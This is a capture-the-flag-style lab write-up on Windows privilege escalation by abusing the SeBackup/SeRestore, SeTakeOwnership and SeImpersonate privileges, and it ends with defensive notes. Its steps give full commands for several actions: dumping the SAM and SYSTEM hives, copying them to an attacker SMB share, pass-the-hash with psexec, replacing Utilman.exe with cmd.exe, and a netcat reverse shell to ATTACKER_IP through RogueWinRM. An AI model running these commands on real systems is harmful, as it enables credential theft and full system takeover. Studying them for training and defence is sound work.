# Windows Privilege Escalation — Abusing Dangerous Privileges

**Category:** Privilege Escalation / Windows Internals
**Environment:** TryHackMe lab (isolated training VM)
**Tools:** Impacket suite (`smbserver.py`, `secretsdump.py`, `psexec.py`), `takeown`, `icacls`, RogueWinRM, Netcat

## Overview

Windows user tokens can carry privileges that, on their own, look harmless but
grant an effective path to `NT AUTHORITY\SYSTEM` when combined with the right
technique. This write-up covers three such privileges — `SeBackup`/`SeRestore`,
`SeTakeOwnership`, and `SeImpersonate`/`SeAssignPrimaryToken` — and how each
one was abused in a lab environment to escalate from a low-privileged account
to SYSTEM.

---

## 1. SeBackup / SeRestore

**Concept:** These privileges let a process read and write *any* file on the
system, bypassing normal DACL (permission) checks — because backup/restore
tools are expected to need that kind of access. In the wrong hands, that means
an attacker can read files they'd otherwise be denied, including the registry
hives that hold password hashes.

**Abuse path:** Dump the SAM and SYSTEM registry hives, exfiltrate them to an
attacker-controlled machine, extract the local password hashes, and use a
**Pass-the-Hash** attack to authenticate as Administrator without ever
knowing the plaintext password.

### Steps

1. From an elevated command prompt on the target, save the registry hives
   that store local credentials:

   ```dos
   reg save hklm\system C:\Users\<user>\system.hive
   reg save hklm\sam C:\Users\<user>\sam.hive
   ```

2. On the attacker machine, stand up an SMB share to receive the files:

   ```bash
   python3 /opt/impacket/examples/smbserver.py -smb2support -username <smbuser> -password <smbpass> public .
   ```

3. From the target, copy the hives over to the attacker's share:

   ```dos
   copy C:\Users\<user>\sam.hive \\<ATTACKER_IP>\public\
   copy C:\Users\<user>\system.hive \\<ATTACKER_IP>\public\
   ```

4. Extract the password hashes offline:

   ```bash
   python3 /opt/impacket/examples/secretsdump.py -sam sam.hive -system system.hive LOCAL
   ```

5. Authenticate as Administrator using the recovered hash (no cracking
   needed) and get a SYSTEM shell:

   ```bash
   python3 /opt/impacket/examples/psexec.py -hashes <LM_HASH>:<NT_HASH> administrator@<TARGET_IP>
   ```

**Why it works:** `SeBackup`/`SeRestore` were designed for legitimate backup
software, but the OS has no way to tell "backup software reading the SAM
hive" apart from "attacker reading the SAM hive" — the privilege itself is
the only gate, and once it's granted, file ACLs stop mattering.

---

## 2. SeTakeOwnership

**Concept:** This privilege lets a user take ownership of *any* file or
object on the system, even ones they have no access to. Ownership, in turn,
lets the new owner grant themselves whatever permissions they want — so
"can take ownership" quietly implies "can grant full control."

**Abuse path:** Take ownership of a SYSTEM-level accessibility binary
(`Utilman.exe`, the Ease of Access tool launchable from the lock screen),
swap it for a copy of `cmd.exe`, then trigger it from the lock screen —
before Windows asks for a password — to get a SYSTEM command prompt.

### Steps

1. Take ownership of the target binary and grant full control to the
   current user:

   ```dos
   takeown /f C:\Windows\System32\Utilman.exe
   icacls C:\Windows\System32\Utilman.exe /grant <user>:F
   ```

2. Replace it with a copy of the command shell:

   ```dos
   cd C:\Windows\System32
   copy cmd.exe utilman.exe
   ```

3. Lock the workstation and click the **Ease of Access** button on the lock
   screen — it launches `utilman.exe`, which is now `cmd.exe`, running with
   SYSTEM privileges because accessibility tools are started before login.

**Why it works:** The lock screen trusts that `Utilman.exe` is the real
accessibility tool and launches it with SYSTEM rights by design. `SeTakeOwnership`
removes the one barrier (file ownership) that would normally stop a
low-privileged user from replacing it.

---

## 3. SeImpersonate / SeAssignPrimaryToken (RogueWinRM)

**Concept:** These privileges let a process impersonate another authenticated
user and act under their security context — intended for services (like IIS
or Network Service) that need to act on behalf of whoever they're serving. If
an attacker can get a privileged *local* service to authenticate to a handler
they control, they can capture and reuse that authentication.

**Abuse path:** Use the **RogueWinRM** technique to trick the BITS (Background
Intelligent Transfer Service) into authenticating against a local named-pipe
listener, which spawns a reverse shell running as SYSTEM.

### Steps

1. On the attacker machine, start a listener to catch the reverse shell:

   ```bash
   nc -lvp 4442
   ```

2. From a foothold on the target (e.g. a web shell), trigger the exploit,
   pointing it at the listener:

   ```dos
   RogueWinRM.exe -p "C:\tools\nc64.exe" -a "-e cmd.exe <ATTACKER_IP> 4442"
   ```

3. The listener receives a shell running as `nt authority\system`.

**Why it works:** BITS runs as SYSTEM and, under certain conditions, can be
coerced into authenticating to a local service. If that local service is
actually the attacker's handler, the attacker ends up executing commands in
BITS's SYSTEM context instead of their own.

---

## Key Takeaway

All three privileges are legitimate Windows access-control features meant for
backup software, administrators, and system services — none of them are bugs.
The lesson is that **Windows privileges are composable attack primitives**:
each one looks narrow in isolation ("can back up files," "can take
ownership," "can impersonate") but combines with normal OS behavior (lock
screen trust, service authentication) to produce full SYSTEM compromise.

## Defensive Notes

- Restrict `SeBackup`, `SeRestore`, `SeTakeOwnership`, `SeImpersonate`, and
  `SeAssignPrimaryToken` to the smallest possible set of accounts — most
  standard users and services never need them.
- Monitor for registry hive exports (`reg save hklm\sam` / `hklm\system`)
  and for `takeown`/`icacls` activity against system binaries — both are
  unusual outside of legitimate administration.
- Keep systems patched against known token-impersonation coercion techniques
  and monitor BITS/WinRM-related authentication events.

---
*Credentials shown as `<placeholder>` were lab-specific training accounts and
have been redacted; this write-up documents the technique, not a specific
environment.*
